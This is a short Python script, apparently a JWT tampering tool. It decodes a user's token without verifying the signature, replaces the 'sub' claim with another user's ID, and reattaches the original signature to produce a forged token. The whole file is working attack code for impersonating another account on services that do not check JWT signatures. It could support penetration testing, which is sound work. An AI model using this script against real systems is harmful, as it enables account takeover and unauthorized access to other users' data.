import jwt
import json
import base64
from getpass import getpass

# Input original token
token = getpass("Enter User A token: ")

# Split JWT into three parts
header, payload, signature = token.split(".")

# Decode payload without verifying signature
data = jwt.decode(
    token,
    options={"verify_signature": False}
)

print("Original payload:", data)

# Change user ID
data["sub"] = input("Enter User B ID: ")

print("Modified payload:", data)

# Encode modified payload
new_payload = base64.urlsafe_b64encode(
    json.dumps(data).encode()
).decode().rstrip("=")

# Keep the original signature
modified_token = f"{header}.{new_payload}.{signature}"

print("\nModified token:")
print(modified_token)